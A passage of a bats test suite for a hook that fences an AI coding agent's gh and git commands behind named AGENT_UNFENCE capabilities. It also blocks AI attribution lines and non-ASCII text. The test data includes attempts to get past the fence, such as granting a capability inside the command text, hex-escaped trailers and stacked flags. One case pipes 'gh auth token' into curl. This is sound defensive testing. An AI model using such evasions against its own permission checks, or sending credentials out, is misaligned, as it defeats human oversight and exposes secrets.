    AGENT_UNFENCE=pr run fire "cd \$(git rev-parse --show-toplevel) && gh pr create --fill"
    [ "$status" -eq 2 ]
}

@test "pr allows the inline heredoc forms" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<EOF
body
EOF
)\""
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<\"EOF\"
body
EOF
)\""
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<-'EOF'
	body
	EOF
)\""
    [ "$status" -eq 0 ]
}

@test "pr blocks a heredoc whose body carries a substitution" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<EOF
\$(cat /tmp/ai/body.md)
EOF
)\""
    [ "$status" -eq 2 ]
}

# a quoted heredoc body is literal, so markdown and dollar signs are fine
# there; the attribution and ascii scans still see it

@test "pr allows backticks and dollars inside a quoted heredoc body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<'EOF'
this PR adds \`make lint-sh\` and drops \$HOME from the \${PATH} lookup.

- \`git push\` costs \$5 (\`\$(true)\`)
EOF
)\""
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<\"EOF\"
\`code\`
EOF
)\""
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<\\EOF
\`code\`
EOF
)\""
    [ "$status" -eq 0 ]
}

@test "pr allows two quoted heredocs on one line" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<'EOF'
\`one\`
EOF
)\" && gh pr create -t 'feat: y' -b \"\$(cat <<'EOF'
\`two\`
EOF
)\""
    [ "$status" -eq 0 ]
}

@test "pr blocks backticks in an unquoted heredoc body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<EOF
\`cat /tmp/ai/body.md\`
EOF
)\""
    [ "$status" -eq 2 ]
}

@test "pr blocks backticks in a plain quoted body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b 'run \`make test\`'"
    [ "$status" -eq 2 ]
}

@test "pr blocks a substitution outside the quoted heredoc" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<'EOF'
\`code\`
EOF
)\" --head \"\$(git branch --show-current)\""
    [ "$status" -eq 2 ]
}

@test "pr blocks a quoted heredoc with no terminator" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<'EOF'
\`code\`
)\""
    [ "$status" -eq 2 ]
}

@test "pr still scans a quoted heredoc body for attribution and ascii" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<'EOF'
does x

Co-Authored-By: Claude <noreply@anthropic.com>
EOF
)\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b \"\$(cat <<'EOF'
does x $(printf '\342\200\224') y
EOF
)\""
    [ "$status" -eq 2 ]
}

# the title takes the same heredoc form; the conventional prefix opens its
# first line

@test "pr allows backticks inside a quoted heredoc title" {
    AGENT_UNFENCE=pr run fire "gh pr create --title \"\$(cat <<'EOF'
docs: note \`bats -j\` needs parallel
EOF
)\" -b b"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t \"\$(cat <<\"EOF\"
fix(hooks): drop \$HOME from \`git push\`
EOF
)\" -b b"
    [ "$status" -eq 0 ]
}

@test "pr blocks a heredoc title without a conventional prefix" {
    AGENT_UNFENCE=pr run fire "gh pr create --title \"\$(cat <<'EOF'
Add \`bats -j\`
EOF
)\" -b b"
    [ "$status" -eq 2 ]
}

@test "pr blocks backticks in an unquoted heredoc title" {
    AGENT_UNFENCE=pr run fire "gh pr create --title \"\$(cat <<EOF
docs: \`cat /tmp/ai/msg\`
EOF
)\" -b b"
    [ "$status" -eq 2 ]
}

@test "pr blocks backticks in a plain quoted title" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'docs: note \`bats -j\`' -b b"
    [ "$status" -eq 2 ]
}

@test "pr blocks a body file that is not a regular file" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file /dev/stdin < /tmp/ai/body.md"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file /dev/fd/0"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file /tmp"
    [ "$status" -eq 2 ]
}

@test "pr blocks a body file from process substitution" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file <(printf 'x')"
    [ "$status" -eq 2 ]
}

@test "pr blocks --recover" {
    AGENT_UNFENCE=pr run fire "gh pr create --recover /tmp/ai/state.json"
    [ "$status" -eq 2 ]
}

@test "pr blocks gh env overrides" {
    AGENT_UNFENCE=pr run fire "GH_REPO=o/r gh pr create --fill"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "env GH_HOST=ghe.example.com gh pr create --fill"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "GH_TOKEN=x gh pr create --fill"
    [ "$status" -eq 2 ]
}

# attribution and ascii

@test "pr blocks a Co-Authored-By trailer in the body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b 'does x

Co-Authored-By: Claude <noreply@anthropic.com>'"
    [ "$status" -eq 2 ]
}

@test "pr blocks a Generated with line in the body" {
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' -b 'does x

Generated with [Claude Code](https://claude.com/claude-code)'"
    [ "$status" -eq 2 ]
}

@test "pr blocks attribution regardless of case, and non-ascii in body or title" {
    for cmd in "gh pr create -t 'feat: x' -b 'co-authored-by: someone'" \
        "gh pr create -t 'feat: x' -b 'a $(printf '\342\200\224') b'" \
        "gh pr create -t 'feat: x' -b '$(printf '\360\237\244\226') generated'" \
        "gh pr create -t 'feat: $(printf '\342\200\234')x$(printf '\342\200\235')' -b b"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# body file

@test "pr blocks a relative, stdin, unexpanded or unreadable body file" {
    for cmd in "gh pr create -t 'feat: x' --body-file body.md" "gh pr create -t 'feat: x' --body-file -" \
        "gh pr create -t 'feat: x' --body-file \$HOME/body.md" "gh pr create -t 'feat: x' --body-file ~/body.md" \
        "gh pr create -t 'feat: x' --body-file $BATS_TEST_TMPDIR/missing.md"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "pr blocks a body file carrying attribution" {
    printf 'does x\n\nCo-Authored-By: Claude <noreply@anthropic.com>\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 2 ]
}

@test "pr blocks a body file with non-ascii content" {
    printf 'does x \342\200\224 and y\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=pr run fire "gh pr create -t 'feat: x' --body-file $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 2 ]
}

# pr lifts gh pr create only

@test "pr does not lift other gh writes, pull-request API writes included" {
    for cmd in "gh pr comment 1 --body x" "gh pr ready 1" "gh pr close 1" "gh pr merge 1" \
        "gh pr create --fill && gh pr merge --auto" "gh issue create --title x --body y" \
        "gh api repos/o/r/pulls -f title=x -f head=b -f base=main" \
        "gh api -X POST repos/o/r/pulls --input body.json" \
        "gh api graphql -f query='mutation { createPullRequest(input: {}) { clientMutationId } }'"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "pr does not lift git push" {
    AGENT_UNFENCE=pr run fire "git push -u origin feature/x && gh pr create --fill"
    [ "$status" -eq 2 ]
}

@test "pr composes with push" {
    AGENT_UNFENCE=push,pr run fire "git push -u origin feature/x && gh pr create --fill"
    [ "$status" -eq 0 ]
}

@test "an unrelated capability does not lift the pr fence" {
    AGENT_UNFENCE=push run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=meta run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
}

@test "an empty AGENT_UNFENCE does not lift the pr fence" {
    AGENT_UNFENCE= run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the pr fence" {
    AGENT_UNFENCE=prs run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=nopr run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
}

@test "the pr capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=pr gh pr create --fill"
    [ "$status" -eq 2 ]
}

# pr also lifts gh pr edit, title and body only, under the create rules

@test "pr allows gh pr edit of the title and body" {
    for cmd in "gh pr edit --title 'feat: better title'" "gh pr edit 12 --body 'updated'" \
        "gh pr edit feature/x -t 'fix(hooks): x' -b 'y'" \
        "gh pr edit https://github.com/o/r/pull/12 --title='docs: x' --body='y'" "gh pr edit -t'chore: x'"; do
        AGENT_UNFENCE=pr run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "pr allows gh pr edit with a heredoc body full of markdown" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body \"\$(cat <<'EOF'
this PR adds \`thing\` -- see below.

- one | two
- \`make test\` passes

| flag | effect |
|---|---|
| -f | force |
EOF
)\""
    [ "$status" -eq 0 ]
}

@test "pr allows gh pr edit with an absolute body file" {
    printf 'updated body\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body-file $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 -F$BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
}

@test "gh pr edit stays blocked without the capability" {
    run fire "gh pr edit 12 --title 'feat: x'"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=pr"* ]]
}

@test "pr does not lift gh pr edit of anything but the title and body" {
    local flag
    for flag in "--add-reviewer someone" "--remove-reviewer someone" "--add-assignee @me" "--remove-assignee @me" "--add-project x" "--remove-project x" "--milestone v1" "-m v1" "--base main" "-B main"; do
        AGENT_UNFENCE=pr run fire "gh pr edit 12 $flag"
        [ "$status" -eq 2 ] || { echo "not blocked: $flag"; return 1; }
        AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'feat: x' $flag"
        [ "$status" -eq 2 ] || { echo "not blocked with a title: $flag"; return 1; }
    done
}

@test "pr does not lift gh pr edit -R / --repo" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'feat: x' -R o/r"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'feat: x' --repo=o/r"
    [ "$status" -eq 2 ]
}

@test "pr edit keeps the create rules for the title and body" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'Better title'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body 'x

Co-Authored-By: Claude <noreply@anthropic.com>'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body 'a $(printf '\342\200\224') b'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body \"\$(cat /tmp/ai/body.md)\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body-file body.md"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "GH_REPO=o/r gh pr edit 12 --title 'feat: x'"
    [ "$status" -eq 2 ]
}

@test "pr edit allows a quoted heredoc title" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title \"\$(cat <<'EOF'
docs: note \`bats -j\` needs parallel
EOF
)\""
    [ "$status" -eq 0 ]
}

@test "a flag hidden inside a quoted body is not a flag" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body 'pass --add-reviewer someone to gh'"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --body 'do not --add-reviewer' --add-reviewer someone"
    [ "$status" -eq 2 ]
}

@test "pr edit does not lift a second gh write on the line" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'feat: x' && gh pr ready 12"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'feat: x'; gh pr edit 12 --add-reviewer someone"
    [ "$status" -eq 2 ]
}

@test "pr does not lift gh issue edit, nor issue gh pr edit" {
    AGENT_UNFENCE=pr run fire "gh issue edit 1 --title x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh pr edit 1 --title 'feat: x'"
    [ "$status" -eq 2 ]
}

# -- the issue capability -------------------------------------------------
# AGENT_UNFENCE=issue lifts `gh issue create` against the current repo, with
# the pr capability's body rules and no title-prefix rule. every other issue
# write, gh pr create and git push stay where they were.

@test "issue allows gh issue create with a title and body" {
    AGENT_UNFENCE=issue run fire "gh issue create --title 'flaky test on 26.10' --body 'details'"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t 'Add thing' -b 'body'"
    [ "$status" -eq 0 ]
}

@test "issue allows a heredoc body with markdown" {
    AGENT_UNFENCE=issue run fire "gh issue create -t 'flaky test' -b \"\$(cat <<'EOF'
\`make test\` fails on 26.10:

- \`libselinux1\` pulls systemd
EOF
)\""
    [ "$status" -eq 0 ]
}

@test "issue allows a readable absolute body file, glued or stacked too" {
    printf 'details\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=issue run fire "gh issue create -t x --body-file $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -F$BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -wF $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
}

@test "issue allows --web, labels, assignees, milestones, and after a read on the same line" {
    for cmd in "gh issue create --web" "gh issue create -t x -b y -l bug -a @me -m v1.0" \
        "gh issue create -wt x -b y" "gh issue list --state open && gh issue create -t x -b y"; do
        AGENT_UNFENCE=issue run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "gh issue create stays blocked without the capability" {
    run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=issue"* ]]
}

@test "issue does not lift -R / --repo, glued or stacked" {
    for cmd in "gh issue create -t x -b y -R o/r" "gh issue create -t x -b y --repo=o/r" \
        "gh issue create -t x -b y -wR o/r" "gh issue create -t x -b y -Ro/r"; do
        AGENT_UNFENCE=issue run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "issue blocks gh env overrides and --recover" {
    AGENT_UNFENCE=issue run fire "GH_REPO=o/r gh issue create -t x -b y"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create --recover /tmp/ai/state.json"
    [ "$status" -eq 2 ]
}

@test "issue blocks attribution and non-ascii" {
    AGENT_UNFENCE=issue run fire "gh issue create -t x -b 'seen by

Generated with [Claude Code](https://claude.com/claude-code)'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t 'x $(printf '\342\200\224') y' -b b"
    [ "$status" -eq 2 ]
}

@test "issue blocks substitutions outside a quoted heredoc" {
    AGENT_UNFENCE=issue run fire "gh issue create -t x -b \"\$(cat /tmp/ai/body.md)\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -b \"\$BODY\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -b \$'Co-Auth\\x6fred-By: x'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -b 'run \`make test\`'"
    [ "$status" -eq 2 ]
}

@test "issue blocks a body file that is relative, stdin, missing or tainted" {
    AGENT_UNFENCE=issue run fire "gh issue create -t x --body-file body.md"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -F -"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue create -t x -F $BATS_TEST_TMPDIR/missing.md"
    [ "$status" -eq 2 ]
    printf 'details\n\nCo-Authored-By: Claude <noreply@anthropic.com>\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=issue run fire "gh issue create -t x -F $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 2 ]
}

@test "issue does not lift the other issue writes" {
    for cmd in "gh issue comment 1 --body x" "gh issue edit 1 --add-label bug" "gh issue close 1" \
        "gh issue delete 1" "gh issue transfer 1 o/r" "gh issue develop 1" \
        "gh issue create -t x -b y && gh issue pin 1"; do
        AGENT_UNFENCE=issue run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "issue does not lift a gh api issue write" {
    AGENT_UNFENCE=issue run fire "gh api repos/o/r/issues -f title=x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh api graphql -f query='mutation { createIssue(input: {}) { clientMutationId } }'"
    [ "$status" -eq 2 ]
}

@test "issue does not lift gh pr create or git push" {
    AGENT_UNFENCE=issue run fire "gh pr create --fill"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "git push origin feature/x"
    [ "$status" -eq 2 ]
}

@test "issue composes with pr" {
    AGENT_UNFENCE=pr,issue run fire "gh pr create --fill && gh issue create -t x -b y"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=issue run fire "gh pr create --fill && gh issue create -t x -b y"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=pr run fire "gh pr create --fill && gh issue create -t x -b y"
    [ "$status" -eq 2 ]
}

@test "an unrelated capability does not lift the issue fence" {
    AGENT_UNFENCE=pr run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=meta run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
}

@test "an empty AGENT_UNFENCE does not lift the issue fence" {
    AGENT_UNFENCE= run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the issue fence" {
    AGENT_UNFENCE=issues run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=noissue run fire "gh issue create -t x -b y"
    [ "$status" -eq 2 ]
}

@test "the issue capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=issue gh issue create -t x -b y"
    [ "$status" -eq 2 ]
}

# issue also lifts gh issue edit, title and body only

@test "issue allows gh issue edit of the title and body" {
    AGENT_UNFENCE=issue run fire "gh issue edit 1 --title 'better title'"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=issue run fire "gh issue edit 1 -b 'updated'"
    [ "$status" -eq 0 ]
    printf 'updated\n' > "$BATS_TEST_TMPDIR/body.md"
    AGENT_UNFENCE=issue run fire "gh issue edit 1 --body-file $BATS_TEST_TMPDIR/body.md"
    [ "$status" -eq 0 ]
}

@test "gh issue edit stays blocked without the capability" {
    run fire "gh issue edit 1 --title x"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=issue"* ]]
}

@test "issue does not lift gh issue edit of anything but the title and body" {
    local flag
    for flag in "--add-label bug" "--remove-label bug" "--add-assignee @me" "--add-project x" "--milestone v1" "-m v1" "-R o/r"; do
        AGENT_UNFENCE=issue run fire "gh issue edit 1 --title x $flag"
        [ "$status" -eq 2 ] || { echo "not blocked: $flag"; return 1; }
    done
}

@test "issue edit keeps the body rules" {
    AGENT_UNFENCE=issue run fire "gh issue edit 1 --body 'Generated with [Claude Code](https://claude.com/claude-code)'"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue edit 1 --body \"\$BODY\""
    [ "$status" -eq 2 ]
}

# -- the labels capability ------------------------------------------------
# AGENT_UNFENCE=labels lifts --add-label / --remove-label on gh pr edit and
# gh issue edit, nothing else. pr covers labels on a PR by itself.

@test "labels allows adding and removing labels on a PR or an issue" {
    for cmd in "gh pr edit 12 --add-label bug" "gh pr edit 12 --remove-label wip" \
        "gh pr edit --add-label bug,needs-review --remove-label wip" "gh pr edit feature/x --add-label=bug" \
        "gh issue edit 1 --add-label bug" "gh issue edit 1 --remove-label 'help wanted'"; do
        AGENT_UNFENCE=labels run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "pr covers labels on a PR by itself" {
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --add-label bug --remove-label wip"
    [ "$status" -eq 0 ]
    AGENT_UNFENCE=pr run fire "gh pr edit 12 --title 'feat: x' --add-label bug"
    [ "$status" -eq 0 ]
}

@test "pr does not cover labels on an issue, nor issue labels at all" {
    AGENT_UNFENCE=pr run fire "gh issue edit 1 --add-label bug"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue run fire "gh issue edit 1 --add-label bug"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=issue,labels run fire "gh issue edit 1 --title x --add-label bug"
    [ "$status" -eq 0 ]
}

@test "labels does not cover the title or body" {
    AGENT_UNFENCE=labels run fire "gh pr edit 12 --add-label bug --title 'feat: x'"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=pr"* ]] || false
    AGENT_UNFENCE=labels run fire "gh issue edit 1 --body x"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=labels,pr run fire "gh pr edit 12 --add-label bug --title 'feat: x'"
    [ "$status" -eq 0 ]
}

@test "labels does not lift the other edit flags" {
    AGENT_UNFENCE=labels run fire "gh pr edit 12 --add-label bug --add-reviewer someone"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=labels run fire "gh issue edit 1 --add-label bug --milestone v1"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=labels run fire "gh pr edit 12 --add-label bug -R o/r"
    [ "$status" -eq 2 ]
}

@test "labels does not lift create, label definitions, or other gh writes" {
    for cmd in "gh pr create --fill -l bug" "gh issue create -t x -b y -l bug" "gh label create bug" \
        "gh label delete bug" "gh pr edit 12 --add-label bug && gh pr ready 12" \
        "gh api repos/o/r/issues/1/labels -f labels[]=bug"; do
        AGENT_UNFENCE=labels run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "labels keeps the literal-text rule" {
    AGENT_UNFENCE=labels run fire "gh pr edit 12 --add-label \"\$LABEL\""
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=labels run fire "GH_REPO=o/r gh pr edit 12 --add-label bug"
    [ "$status" -eq 2 ]
}

@test "gh pr edit of labels stays blocked without a capability, naming both" {
    run fire "gh pr edit 12 --add-label bug"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=labels"* ]] || false
    [[ "$output" == *"AGENT_UNFENCE=pr"* ]]
}

@test "an unrelated capability does not lift the labels fence" {
    AGENT_UNFENCE=push run fire "gh pr edit 12 --add-label bug"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=meta run fire "gh issue edit 1 --add-label bug"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the labels fence" {
    AGENT_UNFENCE=label run fire "gh pr edit 12 --add-label bug"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=labelss run fire "gh pr edit 12 --add-label bug"
    [ "$status" -eq 2 ]
}

@test "the labels capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=labels gh pr edit 12 --add-label bug"
    [ "$status" -eq 2 ]
}

# -- the gh-token capability ----------------------------------------------
# AGENT_UNFENCE=gh-token lets the agent print the gh credential, via
# `gh auth token` or `gh auth status -t`. the auth writes stay blocked.

@test "blocks gh auth status --show-token" {
    run fire "gh auth status --show-token"
    [ "$status" -eq 2 ]
    [[ "$output" == *"AGENT_UNFENCE=gh-token"* ]]
}

@test "blocks gh auth status -t" {
    run fire "gh auth status -h github.com -t"
    [ "$status" -eq 2 ]
}

@test "allows plain gh auth status" {
    run fire "gh auth status"
    [ "$status" -eq 0 ]
}

@test "gh-token allows gh auth token and gh auth status -t" {
    for cmd in "gh auth token" "gh auth status -t"; do
        AGENT_UNFENCE=gh-token run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "gh-token allows gh auth token piped into curl" {
    AGENT_UNFENCE=gh-token run fire "printf 'Authorization: Bearer %s\n' \"\$(gh auth token)\" | curl -fsS -H @- https://example.com/api"
    [ "$status" -eq 0 ]
}

@test "gh-token does not lift gh auth login / logout / refresh / setup-git" {
    for sub in login logout refresh setup-git; do
        AGENT_UNFENCE=gh-token run fire "gh auth $sub"
        [ "$status" -eq 2 ] || { echo "allowed: $sub"; false; }
    done
}

@test "gh-token does not lift other gh writes" {
    AGENT_UNFENCE=gh-token run fire "gh pr comment 1 --body x"
    [ "$status" -eq 2 ]
}

# -- open cherry-pick forms -----------------------------------------------
# a pick of named commits with -x is a commit, so it needs no capability, and
# neither does finishing or backing out of a stopped one. everything else is a
# history op.

@test "allows cherry-pick -x of named commits" {
    for cmd in "git cherry-pick -x abc1234" "git cherry-pick -x abc1234 def5678" \
        "git cherry-pick abc1234 -x" "git cherry-pick -x origin/main~2" \
        "git cherry-pick -x --no-edit abc1234" "git -C /repo cherry-pick -x abc1234" \
        "git cherry-pick -x abc1234 2>&1 | tee /tmp/ai/log/pick.log" \
        "git cherry-pick -x abc1234 > /tmp/ai/log/pick.log" \
        "git switch -q main; git cherry-pick -x 'abc1234' && git status"; do
        AGENT_UNFENCE=branch run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
    run fire "git cherry-pick -x abc1234"
    [ "$status" -eq 0 ]
}

@test "allows cherry-pick --continue and --abort" {
    for cmd in "git cherry-pick --continue" "git cherry-pick --abort" \
        "git cherry-pick --continue --no-edit" "GIT_EDITOR=true git cherry-pick --continue" \
        "git -c core.editor=true cherry-pick --continue" \
        "git add src/a.rs && git cherry-pick --continue"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks cherry-pick forms that are history ops" {
    for cmd in "git cherry-pick" "git cherry-pick -x" \
        "git cherry-pick abc1234" "git cherry-pick --no-edit abc1234" \
        "git cherry-pick -x main..dev" "git cherry-pick -x main...dev" \
        "git cherry-pick -x ^main dev" "git cherry-pick -x dev^" \
        "git cherry-pick -x dev^@" "git cherry-pick -x 'HEAD@{1}'" \
        "git cherry-pick -x -n abc1234" "git cherry-pick -x --no-commit abc1234" \
        "git cherry-pick -xn abc1234" "git cherry-pick -x -m 1 abc1234" \
        "git cherry-pick -x -X theirs abc1234" "git cherry-pick -X abc1234" \
        "git cherry-pick -x --strategy=ours abc1234" \
        "git cherry-pick -x --strategy-option theirs abc1234" \
        "git cherry-pick -x -e abc1234" "git cherry-pick -x --edit abc1234" \
        "git cherry-pick -x --allow-empty abc1234" "git cherry-pick -x --ff abc1234" \
        "git cherry-pick -x --stdin" "git cherry-pick -x -- abc1234" \
        "git cherry-pick --skip" "git cherry-pick --quit" \
        "git cherry-pick --cont" "git cherry-pick --ab" \
        "git cherry-pick --continue --abort" "git cherry-pick --continue abc1234" \
        "git cherry-pick -x --abort" "git cherry-pick --abort --skip" \
        "git cherry-pick -x \$(git rev-list main..dev)" "git cherry-pick -x \$SHAS" \
        "git cherry-pick -x \`cat shas\`" "git cherry-pick -x abc1234 < shas" \
        "\\git cherry-pick abc1234" "git -C /repo cherry-pick abc1234"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "the cherry-pick block names what is open and the capability" {
    run fire "git cherry-pick main..dev"
    [ "$status" -eq 2 ]
    [[ "$output" == *"git cherry-pick -x <commit>"* ]] || false
    [[ "$output" == *"AGENT_UNFENCE=history"* ]]
}

@test "each cherry-pick on a line is judged on its own" {
    for cmd in "git cherry-pick -x abc1234 && git cherry-pick def5678" \
        "git cherry-pick -x abc1234; git cherry-pick --skip" \
        "git cherry-pick --abort; git cherry-pick main..dev" \
        $'git cherry-pick -x abc1234\ngit cherry-pick def5678'; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "an open cherry-pick does not vouch for the rest of the line" {
    run fire "git cherry-pick -x abc1234 && git push origin main"
    [ "$status" -eq 2 ]
    run fire "git cherry-pick -x abc1234 && git rebase main"
    [ "$status" -eq 2 ]
}

@test "history lifts the remaining cherry-pick forms" {
    for cmd in "git cherry-pick main..dev" "git cherry-pick -n abc1234" \
        "git cherry-pick --skip" "git cherry-pick -m 1 abc1234"; do
        AGENT_UNFENCE=history run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "no other capability lifts the remaining cherry-pick forms" {
    AGENT_UNFENCE=branch,push,pr,issue,labels,remote,gh-token,meta run fire "git cherry-pick main..dev"
    [ "$status" -eq 2 ]
}

# -- denial tiers ---------------------------------------------------------
# each case is <capability>|<command>.

